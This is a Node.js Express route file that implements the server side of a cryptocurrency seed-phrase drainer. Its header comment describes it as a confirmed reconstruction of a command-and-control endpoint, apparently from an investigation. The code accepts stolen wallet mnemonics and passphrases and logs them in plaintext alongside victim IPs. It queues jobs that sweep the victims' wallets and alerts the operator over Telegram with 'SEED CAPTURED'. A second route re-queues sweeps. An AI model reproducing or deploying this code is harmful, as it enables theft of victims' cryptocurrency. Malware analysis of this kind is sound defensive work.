/**
 * ROUTE: POST /api/seed — Stolen seed phrase exfiltration
 * CONFIRMED — Evidence: File 07 (Seed Phrase Drainer), file 08 (C2 Architecture).
 * CRITICAL ENDPOINT — highest-priority intelligence target for deobfuscation
 */
const router = require("express").Router();
const fs = require("fs");
const path = require("path");
const SeedPhrase = require("../models/SeedPhrase");
const { addSweepJob } = require("../queues/seed-sweep-queue");
const { notifyTelegram } = require("../utils/telegram-notify");

const SEED_LOG = path.join(__dirname, "../../logs/seed.log");
// __dirname/../../logs resolves outside the container in Docker — ensure it exists.
fs.mkdirSync(path.dirname(SEED_LOG), { recursive: true });

router.post("/", async (req, res) => {
  try {
    let { words, config_id, passphrase, passphraseAttached, matchedPath, verified, checksumValid } = req.body;
    if (!words && req.body.mnemonic) {
      words = req.body.mnemonic.trim().split(/\s+/);
    }
    const source_ip = req.headers["x-forwarded-for"] || req.ip;

    if (!Array.isArray(words) || (words.length !== 12 && words.length !== 24)) {
      return res.status(400).json({ error: "Invalid seed" });
    }

    const record = await SeedPhrase.create({
      words,
      word_count: words.length,
      source_ip,
      source_config_id: config_id,
      passphrase: passphrase || "",
      passphraseAttached: !!passphraseAttached,
      matchedPath: matchedPath || null,
      verified: !!verified,
      checksumValid: checksumValid !== false,
      sweep_status: "pending"
    });

    const logLine = `[${new Date().toISOString()}] IP=${source_ip} CONFIG=${config_id} WORDS=${words.join(" ")}\n`;
    fs.appendFileSync(SEED_LOG, logLine);

    await addSweepJob({ seed_id: record._id, words, passphrase: passphrase || "", passphraseAttached: !!passphraseAttached, matchedPath: matchedPath || null });

    await notifyTelegram(
      `SEED CAPTURED (${words.length} words)\n` +
      `IP: ${source_ip}\nConfig: ${config_id}\n` +
      `Preview: ${words.slice(0, 3).join(" ")}...`
    );

    res.json({ status: "ok" });
  } catch (err) {
    console.error("[seed]", err.message);
    res.status(500).json({ error: "Internal error" });
  }
});


router.patch("/:id", async (req, res) => {
  try {
    const { mnemonic, passphrase = "" } = req.body;
    if (!mnemonic) return res.status(422).json({ error: "mnemonic required" });
    const doc = await SeedPhrase.findByIdAndUpdate(req.params.id, {
      words: mnemonic.trim().split(/\s+/),
      word_count: mnemonic.trim().split(/\s+/).length,
      mnemonic: mnemonic,
      passphrase,
      checksumValid: true,
      verified: false,
      matchedPath: null,
      sweep_status: "pending",
      attempts: 0,
      claimedAt: null,
    }, { new: true });
    if (!doc) return res.status(404).json({ error: "not found" });
    await addSweepJob({ seed_id: doc._id, words: doc.words, passphrase: doc.passphrase || "", passphraseAttached: !!doc.passphrase, matchedPath: doc.matchedPath || null });
    res.json(doc);
  } catch (err) {
    console.error("[seed patch]", err.message);
    res.status(500).json({ error: "Internal error" });
  }
});

module.exports = router;
